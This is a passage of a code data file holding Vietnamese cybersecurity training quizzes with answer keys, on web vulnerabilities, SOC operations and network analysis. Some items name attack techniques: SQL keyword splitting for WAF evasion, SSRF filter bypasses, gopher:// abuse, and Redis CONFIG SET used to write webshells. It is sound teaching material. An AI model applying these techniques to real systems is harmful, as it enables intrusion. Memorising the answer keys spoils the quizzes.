    rfc: "RFC 8446 (TLS 1.3) · RFC 5280 (X.509 PKI)",
    references: [
      { code: "RFC 8446", title: "The Transport Layer Security (TLS) Protocol Version 1.3", url: "https://datatracker.ietf.org/doc/html/rfc8446" },
      { code: "RFC 5280", title: "Internet X.509 Public Key Infrastructure Certificate", url: "https://datatracker.ietf.org/doc/html/rfc5280" },
    ],
  },
}

const BACKEND_SLUG_ALIAS = {
  "mod-net101": "mod-net301",
  "mod-cloud201": "mod-cld401",
  "mod-pwn301": "mod-rev501",
  "mod-crypto101": "mod-sec101",
}

const EXTRA_LESSON_QUIZZES = {
  "mod-web201:s1": [
    {
      question: "Khi trình duyệt gửi Preflight Request (OPTIONS) trong cơ chế CORS, header nào xác định các HTTP method được phép từ cross-origin?",
      options: [
        "Access-Control-Allow-Methods",
        "Access-Control-Request-Headers",
        "X-Frame-Options",
        "Strict-Transport-Security",
      ],
      correct: 0,
      explanation: "Server trả về Access-Control-Allow-Methods để khai báo danh sách phương thức HTTP (GET, POST, PUT, DELETE...) được phép thực thi từ Origin khác.",
    },
    {
      question: "Tại sao việc dùng Regex yếu như `/bank\\.com/.test(origin)` để kiểm tra CORS Origin lại dễ bị bypass?",
      options: [
        "Vì Regex không hỗ trợ giao thức HTTPS",
        "Vì kẻ tấn công có thể đăng ký domain dạng `evil-bank.com` hoặc `bank.com.attacker.site` để khớp chuỗi con",
        "Vì trình duyệt tự động bỏ qua header Origin khi dùng Regex",
        "Vì Regex chỉ kiểm tra phần path của URL",
      ],
      correct: 1,
      explanation: "Regex không neo đầu/cuối (`^` và `$`) hoặc không escape dấu chấm sẽ khớp với tên miền giả mạo chứa chuỗi `bank.com`.",
    },
    {
      question: "Header nào cần được thêm vào response khi server trả về `Access-Control-Allow-Origin` động theo whitelist để tránh lỗi Cache Poisoning?",
      options: [
        "Cache-Control: public",
        "Vary: Origin",
        "X-Content-Type-Options: nosniff",
        "Referrer-Policy: no-referrer",
      ],
      correct: 1,
      explanation: "`Vary: Origin` báo cho CDN/proxy biết response phụ thuộc vào header `Origin` của request, ngăn chặn việc phục vụ nhầm response cho domain khác.",
    },
    {
      question: "Trong HTTP/1.1 và HTTP/2, tình trạng Request Smuggling thường phát sinh từ sự bất đồng bộ giữa hai thành phần nào?",
      options: [
        "Client và DNS Resolver",
        "Reverse Proxy (Frontend) và Backend Server khi phân tích Content-Length / Transfer-Encoding",
        "Database và ORM",
        "TLS Certificate và OCSP Responder",
      ],
      correct: 1,
      explanation: "HTTP Request Smuggling xảy ra khi Proxy và Backend xử lý khác nhau giữa `Content-Length` và `Transfer-Encoding: chunked`.",
    },
  ],
  "mod-web201:s2": [
    {
      question: "Kỹ thuật khai thác SQL Injection nào dựa vào độ trễ thời gian phản hồi của database khi ứng dụng không hiển thị dữ liệu hay thông báo lỗi?",
      options: [
        "Error-based SQLi",
        "UNION-based SQLi",
        "Time-based Blind SQLi",
        "Second-order XSS",
      ],
      correct: 2,
      explanation: "Time-based Blind SQLi dùng các hàm như `SLEEP()` hoặc `pg_sleep()` kết hợp điều kiện đúng/sai để suy luận từng ký tự dữ liệu qua thời gian phản hồi.",
    },
    {
      question: "Lệnh `UNION SELECT` trong SQL Injection yêu cầu điều kiện bắt buộc nào về cấu trúc truy vấn gốc?",
      options: [
        "Phải có cùng số lượng cột và kiểu dữ liệu tương thích với câu SELECT ban đầu",
        "Phải chạy với quyền DBA / sa",
        "Phải sử dụng giao thức HTTPS",
        "Chỉ hoạt động trên bảng có khóa ngoại",
      ],
      correct: 0,
      explanation: "Toán tử UNION trong SQL bắt buộc các câu truy vấn thành phần phải có số cột bằng nhau và kiểu dữ liệu tương thích.",
    },
    {
      question: "Kẻ tấn công dùng bình luận nội tuyến `UN/**/ION SEL/**/ECT` hoặc mã hóa `%09` nhằm mục đích gì?",
      options: [
        "Tăng tốc độ truy vấn của MySQL",
        "Vượt qua các bộ lọc chữ ký từ khóa đơn giản của WAF (WAF Evasion)",
        "Mã hóa kết quả trả về từ database",
        "Tạo kết nối SSH tới máy chủ",
      ],
      correct: 1,
      explanation: "WAF dựa trên signature thường tìm từ khóa `UNION SELECT` liên tiếp; việc chèn comment hoặc ký tự tab (`%09`) giúp bypass regex mà SQL parser vẫn hiểu.",
    },
    {
      question: "Trong Java JDBC / Spring Boot, API nào đảm bảo tham số hóa truy vấn an toàn chống SQL Injection?",
      options: [
        "Statement.executeQuery() với nối chuỗi",
        "PreparedStatement với placeholder `?` và `setString()`/`setLong()`",
        "String.format() trước khi gọi execute()",
        "Base64.getEncoder().encodeToString()",
      ],
      correct: 1,
      explanation: "PreparedStatement biên dịch trước cấu trúc câu lệnh SQL và truyền giá trị người dùng dưới dạng tham số tách biệt.",
    },
  ],
  "mod-web201:s3": [
    {
      question: "Trong ngữ cảnh DOM-based XSS, cặp thành phần nào mô tả luồng dữ liệu từ nơi kẻ tấn công kiểm soát đến nơi thực thi mã?",
      options: [
        "Header và Footer",
        "Source (ví dụ `location.hash`) và Sink (ví dụ `innerHTML`, `eval`)",
        "Cookie và LocalStorage",
        "DNS và ARP",
      ],
      correct: 1,
      explanation: "DOM XSS xảy ra khi dữ liệu chưa được làm sạch đi từ một Source (như `location.search`, `location.hash`) vào một Sink thực thi HTML/JS như `innerHTML`.",
    },
    {
      question: "Tại sao `element.textContent = userInput` an toàn hơn `element.innerHTML = userInput`?",
      options: [
        "textContent tự động mã hóa AES cho chuỗi",
        "textContent coi toàn bộ đầu vào là văn bản thuần túy, không phân tích cú pháp thẻ HTML hay thực thi script",
        "textContent chỉ chạy trên server",
        "innerHTML không hỗ trợ UTF-8",
      ],
      correct: 1,
      explanation: "`textContent` chèn chuỗi trực tiếp thành text node nên các ký tự `<script>` hoặc `onerror=` không bao giờ được HTML parser thực thi.",
    },
    {
      question: "Cơ chế phòng thủ nào ở tầng HTTP Header giúp hạn chế việc thực thi inline script và giới hạn nguồn tải script hợp lệ?",
      options: [
        "Content-Security-Policy (CSP)",
        "Access-Control-Max-Age",
        "ETag",
        "Accept-Encoding",
      ],
      correct: 0,
      explanation: "Content-Security-Policy (CSP) cho phép chỉ định whitelist nguồn script (`script-src`) và chặn `unsafe-inline` / `eval()`.",
    },
    {
      question: "Loại XSS nào mà payload độc hại được lưu trữ vĩnh viễn trong cơ sở dữ liệu và kích hoạt mỗi khi người dùng khác truy cập trang?",
      options: [
        "Reflected XSS",
        "Stored (Persistent) XSS",
        "Self-XSS",
        "CSS Injection",
      ],
      correct: 1,
      explanation: "Stored XSS lưu payload vào DB (ví dụ bình luận, hồ sơ) và phát tán tự động tới mọi nạn nhân xem trang đó.",
    },
  ],
  "mod-web201:s4": [
    {
      question: "Địa chỉ IP `169.254.169.254` trong các môi trường Cloud (AWS, GCP, Azure) thường đại diện cho dịch vụ nào?",
      options: [
        "Public DNS của Google",
        "Instance Metadata Service (IMDS) chứa thông tin cấu hình và IAM credentials tạm thời",
        "Cổng quản trị Kubernetes Dashboard",
        "Máy chủ NTP đồng bộ thời gian",
      ],
      correct: 1,
      explanation: "169.254.169.254 là địa chỉ link-local của Instance Metadata Service trên các nền tảng cloud lớn.",
    },
    {
      question: "Khi phòng thủ SSRF, tại sao chỉ kiểm tra chuỗi URL không chứa `127.0.0.1` hay `localhost` bằng blacklist vẫn dễ bị bypass?",
      options: [
        "Kẻ tấn công có thể dùng dạng IP thay thế (`0.0.0.0`, `127.1`, `2130706433`, IPv6 `[::1]`) hoặc DNS Rebinding",
        "Vì trình duyệt tự động đổi `localhost` thành `8.8.8.8`",
        "Vì HTTP không hỗ trợ địa chỉ IP",
        "Vì blacklist chỉ hoạt động trên cổng 443",
      ],
      correct: 0,
      explanation: "IP có thể biểu diễn ở dạng thập phân, bát phân, rút gọn hoặc trỏ qua tên miền trung gian (DNS rebinding), nên phải dùng whitelist + kiểm tra IP sau khi resolve DNS.",
    },
    {
      question: "Giao thức nào thường được kẻ tấn công lợi dụng trong lỗ hổng SSRF để gửi payload nhị phân/nhiều dòng tới dịch vụ nội bộ như Redis hoặc SMTP?",
      options: [
        "gopher://",
        "mailto://",
        "tel://",
        "ntp://",
      ],
      correct: 0,
      explanation: "Giao thức `gopher://` cho phép truyền luồng byte tùy ý qua TCP, giúp tương tác trực tiếp với Redis, Memcached hoặc FastCGI.",
    },
    {
      question: "Biện pháp kiến trúc hiệu quả nhất để ngăn SSRF kết nối vào mạng nội bộ từ hàm fetch URL là gì?",
      options: [
        "Chỉ cho phép schema `https://`, đối chiếu hostname với whitelist và chặn toàn bộ dải IP private/link-local sau khi phân giải DNS",
        "Ẩn trường nhập URL trên giao diện người dùng",
        "Tăng timeout của axios lên 60 giây",
        "Dùng phương thức HTTP POST thay cho GET",
      ],
      correct: 0,
      explanation: "Kết hợp whitelist domain, chỉ cho phép HTTP/HTTPS, tắt HTTP redirect tự động và chặn dải IP nội bộ sau DNS resolution giúp triệt tiêu SSRF.",
    },
  ],
  "mod-web201:s5": [
    {
      question: "Lỗ hổng BOLA (Broken Object Level Authorization) trong OWASP API Security Top 10 tương đương với khái niệm nào?",
      options: [
        "IDOR (Insecure Direct Object Reference)",
        "Buffer Overflow",
        "Clickjacking",
        "DNS Cache Poisoning",
      ],
      correct: 0,
      explanation: "BOLA là tên gọi chuẩn hóa trong OWASP API Top 10 cho lỗi IDOR — khi API không kiểm tra quyền sở hữu đối tượng theo ID.",
    },
    {
      question: "Cách khắc phục chuẩn xác nhất cho endpoint `GET /api/users/{id}/invoices` bị lỗi BOLA là gì?",
      options: [
        "Đổi ID số tăng dần sang chuỗi Base64",
        "Xác minh ở tầng backend rằng `currentUser.id` khớp với chủ sở hữu của tài nguyên (hoặc có vai trò ADMIN hợp lệ)",
        "Ẩn nút xem hóa đơn trên giao diện React",
        "Chuyển method từ GET sang PUT",
      ],
      correct: 1,
      explanation: "Kiểm tra quyền sở hữu bắt buộc phải thực hiện ở phía server dựa trên danh tính đã xác thực (`Authentication`/`Principal`).",
    },
    {
      question: "Việc thay đổi ID tuần tự (`1001`, `1002`) sang `UUIDv4` giúp ích gì trong phòng thủ BOLA?",
      options: [
        "Triệt tiêu hoàn toàn lỗ hổng BOLA mà không cần kiểm tra quyền",
        "Giảm khả năng dò quét vét cạn (enumeration) nhưng KHÔNG thay thế được việc kiểm tra phân quyền trên server",
        "Tự động mã hóa dữ liệu trong database",
        "Ngăn chặn tấn công XSS",
      ],
      correct: 1,
      explanation: "UUIDv4 chỉ làm ID khó đoán hơn; nếu UUID bị lộ qua log hoặc URL, kẻ tấn công vẫn truy cập được nếu thiếu kiểm tra authorization.",
    },
    {
      question: "Lỗ hổng Mass Assignment (BFLA / Excessive Data Exposure) xảy ra khi nào?",
      options: [
        "Khi backend bind trực tiếp toàn bộ JSON body từ client vào Entity/Model mà không lọc các trường nhạy cảm như `role` hoặc `isAdmin`",
        "Khi server trả về mã HTTP 404",
        "Khi người dùng nhập sai mật khẩu quá 5 lần",
        "Khi chứng chỉ SSL hết hạn",
      ],
      correct: 0,
      explanation: "Mass Assignment cho phép kẻ tấn công chèn thêm thuộc tính như `role: 'ADMIN'` vào payload JSON để leo thang đặc quyền.",
    },
  ],
  "mod-web201:s6": [
    {
      question: "Trong một chuỗi tấn công Kill Chain hoàn chỉnh, bước 'Lateral Movement' có ý nghĩa gì?",
      options: [
        "Thu thập tên miền phụ công khai trước khi tấn công",
        "Di chuyển ngang từ máy chủ/dịch vụ đã chiếm được ban đầu sang các hệ thống nội bộ khác có giá trị cao hơn",
        "Xóa nhật ký sự kiện trên máy trạm",
        "Khởi tạo chứng chỉ TLS mới",
      ],
      correct: 1,
      explanation: "Lateral Movement là giai đoạn kẻ tấn công mở rộng phạm vi xâm nhập bên trong mạng nội bộ sau điểm đột nhập đầu tiên.",
    },
    {
      question: "Tại sao việc chạy container ứng dụng web với tùy chọn `--read-only` (Read-Only Root Filesystem) giúp giảm thiểu chuỗi tấn công RCE?",
      options: [
        "Ngăn kẻ tấn công ghi webshell, backdoor hoặc công cụ khai thác mới xuống hệ thống tệp của container",
        "Tăng băng thông mạng của container",
        "Tự động vá lỗi SQL Injection trong mã nguồn",
        "Vô hiệu hóa hoàn toàn giao thức TCP",
      ],
      correct: 0,
      explanation: "Read-Only Root Filesystem ngăn chặn việc ghi tệp độc hại (như webshell PHP/JSP) lên đĩa ngay cả khi có lỗ hổng ghi file.",
    },
    {
      question: "Nếu dịch vụ Redis nội bộ không bật xác thực `requirepass` và bị truy cập qua SSRF, lệnh Redis nào thường bị lạm dụng để ghi file lên ổ đĩa?",
      options: [
        "PING và INFO",
        "CONFIG SET dir / CONFIG SET dbfilename / SAVE",
        "GET và TTL",
        "FLUSHDB",
      ],
      correct: 1,
      explanation: "Kẻ tấn công đổi thư mục lưu dump (`CONFIG SET dir`) và tên file (`CONFIG SET dbfilename`) rồi gọi `SAVE` để ghi SSH key hoặc webshell.",
    },
    {
      question: "Nguyên tắc 'Defense in Depth' (Phòng thủ theo chiều sâu) đòi hỏi điều gì?",
      options: [
        "Chỉ cần một tường lửa WAF thật mạnh ở ngoài biên mạng",
        "Triển khai nhiều lớp kiểm soát độc lập (xác thực, phân quyền, vá mã nguồn, phân vùng mạng, giám sát log) để một lớp bị vượt qua vẫn có lớp khác chặn lại",
        "Tắt toàn bộ kết nối Internet của doanh nghiệp",
        "Chỉ dùng mật khẩu dài 32 ký tự",
      ],
      correct: 1,
      explanation: "Defense in Depth kết hợp nhiều tầng bảo vệ từ ứng dụng, dữ liệu, hệ điều hành đến hạ tầng mạng và giám sát.",
    },
  ],
  "mod-soc101:s1": [
    {
      question: "Trong mô hình Pyramid of Pain (David Bianco), loại IoC nào nằm ở đỉnh kim tự tháp và gây khó khăn nhất cho kẻ tấn công khi bị phát hiện?",
      options: [
        "Giá trị băm MD5/SHA-256 của tệp",
        "Địa chỉ IP nguồn",
        "TTPs (Tactics, Techniques, and Procedures)",
        "Tên miền (Domain Names)",
      ],
      correct: 2,
      explanation: "TTPs phản ánh hành vi và kỹ thuật tác chiến; khi bị phát hiện theo TTPs, kẻ tấn công buộc phải thay đổi toàn bộ phương thức và công cụ.",
    },
    {
      question: "Nhiệm vụ chính của chuyên viên SOC Tier 1 (L1 Triage Analyst) là gì?",
      options: [
        "Viết lại mã nguồn ứng dụng bị lỗi",
        "Theo dõi hàng đợi cảnh báo SIEM, xác minh sơ bộ (triage), lọc dương tính giả và leo thang sự cố thật lên Tier 2",
        "Dịch ngược mã độc ransomware bằng assembly",
        "Phê duyệt ngân sách CNTT hàng năm",
      ],
      correct: 1,
      explanation: "SOC Tier 1 chịu trách nhiệm giám sát liên tục, phân loại mức độ ưu tiên và xử lý/leo thang các cảnh báo từ SIEM.",
    },
    {
      question: "Khái niệm 'False Positive' trong vận hành SOC có nghĩa là gì?",
      options: [
        "Hệ thống bỏ sót một cuộc tấn công thật",
        "Cảnh báo được kích hoạt nhưng hoạt động thực tế là hợp pháp, không phải mối đe dọa",
        "Mã độc đã tự xóa khỏi máy trạm",
        "Lỗi mất kết nối cơ sở dữ liệu",
      ],
      correct: 1,
      explanation: "False Positive là cảnh báo giả; quá nhiều False Positive gây hiện tượng mỏi cảnh báo (Alert Fatigue) cho đội ngũ SOC.",
    },
    {
      question: "Chuẩn hóa nhật ký (Log Normalization) trong SIEM nhằm mục đích gì?",
      options: [
        "Xóa bớt 90% log để tiết kiệm ổ cứng",
        "Đưa log từ nhiều nguồn khác nhau (Firewall, Windows, Linux, Proxy) về một lược đồ trường chung (như ECS) để dễ tìm kiếm và tương quan",
        "Mã hóa log bằng RSA trước khi hiển thị",
        "Chuyển toàn bộ log sang định dạng PDF",
      ],
      correct: 1,
      explanation: "Chuẩn hóa trường dữ liệu (ví dụ `source.ip`, `user.name`) giúp viết luật tương quan chéo nhiều thiết bị chính xác.",
    },
  ],
  "mod-soc101:s2": [
    {
      question: "Trong Windows Security Event Log, Event ID `4625` biểu thị sự kiện gì?",
      options: [
        "Đăng nhập thành công",
        "Đăng nhập thất bại (An account failed to log on)",
        "Tạo tài khoản người dùng mới",
        "Khởi động lại dịch vụ hệ thống",
      ],
      correct: 1,
      explanation: "Event ID 4625 ghi nhận các lần đăng nhập thất bại, rất quan trọng để phát hiện Brute Force hoặc Password Spraying.",
    },
    {
      question: "Sysmon Event ID `1` cung cấp thông tin chi tiết nào mà Windows Event Log mặc định thường thiếu?",
      options: [
        "Danh sách gói tin TCP thô",
        "Quá trình tạo tiến trình (Process Creation) kèm đầy đủ CommandLine, ParentProcess và Hash tệp thực thi",
        "Lịch sử duyệt web của trình duyệt",
        "Nhiệt độ CPU máy trạm",
      ],
      correct: 1,
      explanation: "Sysmon Event ID 1 ghi lại đầy đủ tham số dòng lệnh, tiến trình cha (`ParentImage`) và hash, cực kỳ hữu ích để phát hiện Living-off-the-Land.",
    },
    {
      question: "Dấu hiệu nào sau đây trên Windows Event/Sysmon là chỉ báo mạnh của kỹ thuật thực thi mã độc không tệp (Fileless / Encoded PowerShell)?",
      options: [
        "`winword.exe` sinh ra `powershell.exe` với tham số `-EncodedCommand` (`-enc`)",
        "`explorer.exe` mở `notepad.exe`",
        "`svchost.exe` kiểm tra cập nhật Windows Update",
        "`chrome.exe` truy cập cổng 443",
      ],
      correct: 0,
      explanation: "Tiến trình Office (`winword.exe`, `excel.exe`) gọi `powershell.exe -enc ...` là hành vi kinh điển của macro độc hại.",
    },
    {
      question: "Sysmon Event ID `3` theo dõi loại hoạt động nào trên máy chủ?",
      options: [
        "Thay đổi khóa Registry",
        "Kết nối mạng (Network Connection) gắn với từng tiến trình cụ thể",
        "Tạo tệp tin trên đĩa",
        "Xóa nhật ký sự kiện",
      ],
      correct: 1,
      explanation: "Sysmon Event ID 3 ánh xạ chính xác tiến trình nào đã mở kết nối mạng tới IP/port đích nào.",
    },
  ],
  "mod-soc101:s3": [
    {
      question: "Ưu điểm cốt lõi của định dạng Sigma Rules trong Detection Engineering là gì?",
      options: [
        "Chỉ chạy được trên một hãng SIEM duy nhất",
        "Là chuẩn mô tả luật phát hiện dạng YAML trung lập nền tảng, có thể biên dịch sang Splunk, Elastic KQL, QRadar...",
        "Thay thế hoàn toàn tường lửa mạng",
        "Tự động vá lỗ hổng hệ điều hành",
      ],
      correct: 1,
      explanation: "Sigma đóng vai trò như 'Snort cho log', giúp chia sẻ luật phát hiện thống nhất giữa các hệ thống SIEM khác nhau.",
    },
    {
      question: "Trong một tệp Sigma Rule, phần `condition` dùng để làm gì?",
      options: [
        "Xác định phiên bản hệ điều hành của người viết",
        "Kết hợp các khối `selection` và `filter` (ví dụ `selection and not filter`) để quyết định khi nào phát cảnh báo",
        "Chỉ định mật khẩu đăng nhập SIEM",
        "Định dạng màu sắc biểu đồ",
      ],
      correct: 1,
      explanation: "Khối `condition` định nghĩa biểu thức logic kết hợp các tiêu chí khớp (`selection`) và loại trừ (`filter`).",
    },
    {
      question: "Để giảm False Positive cho một luật Sigma phát hiện công cụ quản trị từ xa hợp pháp bị lạm dụng, kỹ sư SOC nên làm gì?",
      options: [
        "Xóa bỏ hoàn toàn luật phát hiện đó",
        "Bổ sung khối `filter` loại trừ các tài khoản quản trị hoặc máy chủ nhảy (jump host) đã được phê duyệt hợp lệ",
        "Tắt dịch vụ thu thập log",
        "Đặt mức độ nghiêm trọng (level) xuống informational và bỏ qua",
      ],
      correct: 1,
      explanation: "Tuning bằng `filter` loại trừ ngữ cảnh hợp pháp giúp giữ độ nhạy phát hiện cao mà không gây nhiễu.",
    },
    {
      question: "Trường `tags` trong Sigma Rule thường gắn với khung tham chiếu nào để phân loại hành vi tấn công?",
      options: [
        "MITRE ATT&CK (ví dụ `attack.execution`, `attack.t1059`)",
        "CSS Grid Layout",
        "ISO 9001",
        "HTML5 Semantic Tags",
      ],
      correct: 0,
      explanation: "Gắn thẻ MITRE ATT&CK giúp đội SOC đo lường độ phủ phát hiện theo từng chiến thuật và kỹ thuật.",
    },
  ],
  "mod-soc101:s4": [
    {
      question: "Kỹ thuật Threat Hunting khác với giám sát cảnh báo SIEM thụ động ở điểm nào?",
      options: [
        "Threat Hunting chỉ thực hiện khi máy chủ đã sập",
        "Threat Hunting chủ động đặt giả thuyết và truy tìm dấu vết đối thủ ẩn náu chưa kích hoạt cảnh báo tự động",
        "Threat Hunting không cần sử dụng dữ liệu log",
        "Threat Hunting chỉ kiểm tra phần cứng mạng",
      ],
      correct: 1,
      explanation: "Threat Hunting là quá trình chủ động đi săn các mối đe dọa tinh vi dựa trên giả thuyết và tình báo mối đe dọa.",
    },
    {
      question: "Trên hệ thống Linux, dấu hiệu nào cho thấy nguy cơ leo thang đặc quyền qua SUID binary?",
      options: [
        "Tệp nhị phân có bit quyền `s` (ví dụ `-rwsr-xr-x`) thuộc sở hữu của `root` nhưng cho phép gọi shell hoặc đọc file tùy ý",
        "Người dùng chạy lệnh `ls -la` trong thư mục `/home`",
        "Hệ thống có nhiều hơn 2 CPU",
        "Dịch vụ `sshd` lắng nghe ở cổng 22",
      ],
      correct: 0,
      explanation: "Khi một binary có bit SUID của root bị lạm dụng (như trong GTFOBins), tiến trình con sinh ra sẽ kế thừa đặc quyền root.",
    },
    {
      question: "Trong Windows, việc kẻ tấn công thêm khóa vào `HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run` nhằm mục đích gì?",
      options: [
        "Tăng tốc độ khởi động Windows",
        "Duy trì quyền truy cập bền bỉ (Persistence) mỗi khi người dùng đăng nhập",
        "Mã hóa phân vùng ổ cứng",
        "Cập nhật driver card màn hình",
      ],
      correct: 1,
      explanation: "Registry Run keys là kỹ thuật Persistence phổ biến (MITRE T1547.001) để tự động chạy mã độc khi đăng nhập.",
    },
    {
      question: "Khi phát hiện tiến trình `lsass.exe` bị truy cập bộ nhớ từ một tiến trình lạ (Sysmon Event ID 10), kỹ thuật nào nhiều khả năng đang diễn ra?",
      options: [
        "Đánh cắp thông tin xác thực / Credential Dumping (ví dụ Mimikatz)",
        "Sao lưu dữ liệu định kỳ",
        "Quét virus hợp pháp của hệ điều hành",
        "Nén tệp log",
      ],
      correct: 0,
      explanation: "Tiến trình `lsass.exe` lưu trữ thông tin xác thực trong bộ nhớ Windows; đọc bộ nhớ `lsass.exe` là dấu hiệu điển hình của Credential Dumping (T1003.001).",
    },
  ],
  "mod-soc101:s5": [
    {
      question: "Theo chuẩn NIST SP 800-61 Rev. 2, thứ tự đúng các giai đoạn xử lý sự cố an ninh mạng là gì?",
      options: [
        "Preparation -> Detection & Analysis -> Containment, Eradication & Recovery -> Post-Incident Activity",
        "Eradication -> Preparation -> Detection -> Recovery",
        "Recovery -> Containment -> Preparation -> Analysis",
        "Detection -> Public Announcement -> Preparation -> Recovery",
      ],
      correct: 0,
      explanation: "NIST SP 800-61 quy định 4 pha chuẩn: Chuẩn bị -> Phát hiện & Phân tích -> Cô lập, Tiêu diệt & Khôi phục -> Bài học sau sự cố.",
    },
    {
      question: "Khi phát hiện máy trạm bị nhiễm Ransomware đang mã hóa dữ liệu, hành động Containment ưu tiên hàng đầu là gì?",
      options: [
        "Tắt nguồn đột ngột toàn bộ trung tâm dữ liệu ngay lập tức",
        "Cô lập mạng máy trạm bị nhiễm (Network Isolation qua EDR/Switch) nhưng giữ nguyên trạng thái bộ nhớ để phục vụ điều tra",
        "Gửi email hỏi kẻ tấn công cách giải mã",
        "Xóa toàn bộ log hệ thống",
      ],
      correct: 1,
      explanation: "Cô lập mạng ngăn ransomware lây lan ngang qua SMB/RDP trong khi vẫn bảo toàn bằng chứng RAM/volatile memory.",
    },
    {
      question: "Vì sao không nên khôi phục hệ thống từ bản sao lưu (Backup) trước khi hoàn tất giai đoạn Eradication?",
      options: [
        "Vì bản sao lưu luôn bị lỗi định dạng",
        "Vì nếu lỗ hổng gốc hoặc backdoor chưa được loại bỏ, kẻ tấn công sẽ lập tức tái xâm nhập hệ thống vừa khôi phục",
        "Vì hệ điều hành không cho phép khôi phục vào ban đêm",
        "Vì backup chỉ lưu được file văn bản",
      ],
      correct: 1,
      explanation: "Phải loại bỏ hoàn toàn nguyên nhân gốc rễ, tài khoản ẩn và mã độc trước khi đưa hệ thống sạch trở lại vận hành.",
    },
    {
      question: "Mục tiêu chính của buổi họp Post-Incident Activity (Lessons Learned) là gì?",
      options: [
        "Tìm cá nhân để kỷ luật",
        "Đánh giá quy trình ứng cứu, cập nhật luật phát hiện SIEM/Playbook và khắc phục lỗ hổng để ngăn tái diễn",
        "Gửi hóa đơn cho nhà cung cấp dịch vụ Internet",
        "Tắt hệ thống giám sát để tránh cảnh báo mới",
      ],
      correct: 1,
      explanation: "Lessons Learned giúp cải thiện năng lực phòng thủ và rút ngắn thời gian phản ứng cho các sự cố tương lai.",
    },
  ],
  "mod-net301:s1": [
    {
      question: "Trong quá trình bắt tay 3 bước TCP (3-Way Handshake), thứ tự các cờ (Flags) được trao đổi giữa Client và Server là gì?",
      options: [
        "SYN -> SYN-ACK -> ACK",
        "ACK -> FIN -> RST",
        "PSH -> URG -> SYN",
        "FIN -> ACK -> SYN",
      ],
      correct: 0,
      explanation: "Client gửi SYN, Server phản hồi SYN-ACK, và Client xác nhận bằng ACK để thiết lập phiên TCP.",
    },
    {
      question: "Bộ lọc hiển thị (Display Filter) nào trong Wireshark chỉ hiển thị các gói tin HTTP có chứa yêu cầu POST?",
      options: [
        "http.request.method == \"POST\"",
        "tcp.port == 80 && udp",
        "ip.addr != POST",
        "dns.qry.type == POST",
      ],
      correct: 0,
      explanation: "`http.request.method == \"POST\"` là cú pháp Display Filter chuẩn của Wireshark để lọc riêng HTTP POST.",
    },
    {
      question: "Sự khác biệt giữa Capture Filter và Display Filter trong Wireshark/TShark là gì?",
      options: [
        "Capture Filter (cú pháp BPF) quyết định gói tin nào được ghi lại từ card mạng; Display Filter lọc trên tập gói tin đã bắt",
        "Capture Filter chỉ dùng cho IPv6",
        "Display Filter làm mất vĩnh viễn gói tin khỏi file PCAP",
        "Hai bộ lọc dùng cú pháp giống hệt nhau",
      ],
      correct: 0,
      explanation: "Capture Filter chạy trước khi lưu gói tin (BPF syntax), còn Display Filter chỉ ẩn/hiện khi phân tích mà không xóa dữ liệu.",
    },
    {
      question: "Tính năng 'Follow TCP Stream' trong Wireshark giúp nhà phân tích làm gì?",
      options: [
        "Tái dựng lại toàn bộ nội dung hội thoại tuần tự của một phiên kết nối TCP giữa hai đầu cuối",
        "Tăng tốc độ đường truyền mạng",
        "Giải mã mọi lưu lượng TLS mà không cần khóa",
        "Chặn địa chỉ IP nguồn trên router",
      ],
      correct: 0,
      explanation: "Follow TCP Stream ghép các segment TCP theo đúng số thứ tự (Sequence Number) để đọc nội dung trao đổi hoàn chỉnh.",
    },
  ],
  "mod-net301:s2": [
    {
      question: "Khi Nmap thực hiện kiểu quét `-sS` (TCP SYN Scan / Half-Open Scan), dấu hiệu nào trong PCAP cho thấy một cổng đang MỞ (Open)?",
      options: [
        "Server trả về gói `SYN-ACK`, sau đó máy quét gửi ngay `RST` thay vì hoàn tất bắt tay",
        "Server trả về gói `RST-ACK`",
        "Server trả về thông báo ICMP Port Unreachable",
        "Không có bất kỳ phản hồi nào sau 5 lần thử",
      ],
      correct: 0,
      explanation: "Ở TCP SYN Scan, cổng mở phản hồi SYN-ACK và scanner gửi RST để đóng nhanh kết nối nửa chừng.",
    },
    {
      question: "Trong Nmap Xmas Scan (`-sX`), các cờ TCP nào được bật trong gói tin gửi đi?",
      options: [
        "FIN, PSH và URG",
        "Chỉ bật SYN",
        "Chỉ bật ACK",
        "Tất cả cờ đều bằng 0",
      ],
      correct: 0,
      explanation: "Xmas Scan bật đồng thời FIN, PSH, URG (nhấp nháy như cây thông Noel) nhằm thăm dò phản hồi RST theo RFC 793.",
    },
    {
      question: "Dấu hiệu nào trong luồng mạng thường cho thấy hành vi dò quét cổng ngang (Horizontal Port Scan)?",
      options: [
        "Một IP nguồn gửi gói SYN tới cùng một cổng (ví dụ 445 hoặc 22) trên hàng loạt IP đích khác nhau trong thời gian ngắn",
        "Một IP truy cập duy nhất cổng 443 của một máy chủ web",
        "Máy trạm gửi gói DHCP Discover khi mới bật máy",
        "Hai máy chủ trao đổi dữ liệu sao lưu qua cổng 873",
      ],
      correct: 0,
      explanation: "Horizontal Scan quét một dịch vụ/cổng cố định trên toàn bộ dải IP mạng để tìm máy chủ có dịch vụ đó.",
    },
    {
      question: "Khi quét cổng UDP (`nmap -sU`), nếu cổng UDP đang ĐÓNG (Closed), máy đích thường phản hồi gói tin nào?",
      options: [
        "ICMP Type 3 Code 3 (Destination Unreachable - Port Unreachable)",
        "TCP RST-ACK",
        "HTTP 404 Not Found",
        "ARP Reply",
      ],
      correct: 0,
      explanation: "Do UDP không có kết nối, cổng đóng được báo lại thông qua bản tin ICMP Type 3 Code 3.",
    },
  ],
  "mod-net301:s3": [
    {
      question: "Bản chất của tấn công đầu độc bảng ARP (ARP Spoofing / Poisoning) là gì?",
      options: [
        "Gửi các gói tin ARP Reply giả mạo để liên kết địa chỉ IP của Gateway/nạn nhân với địa chỉ MAC của kẻ tấn công",
        "Tấn công từ chối dịch vụ làm tràn bộ nhớ DNS",
        "Giải mã khóa RSA 2048-bit bằng máy tính lượng tử",
        "Thay đổi file `/etc/hosts` từ xa qua HTTP",
      ],
      correct: 0,
      explanation: "Giao thức ARP không có cơ chế xác thực, nên thiết bị mạng sẽ cập nhật bảng ARP cache theo gói ARP Reply giả mạo.",
    },
    {
      question: "Tính năng nào trên thiết bị Switch doanh nghiệp giúp ngăn chặn triệt để tấn công ARP Spoofing trong mạng LAN?",
      options: [
        "Dynamic ARP Inspection (DAI) kết hợp DHCP Snooping",
        "Port Mirroring (SPAN)",
        "Wake-on-LAN",
        "Tắt giao thức STP",
      ],
      correct: 0,
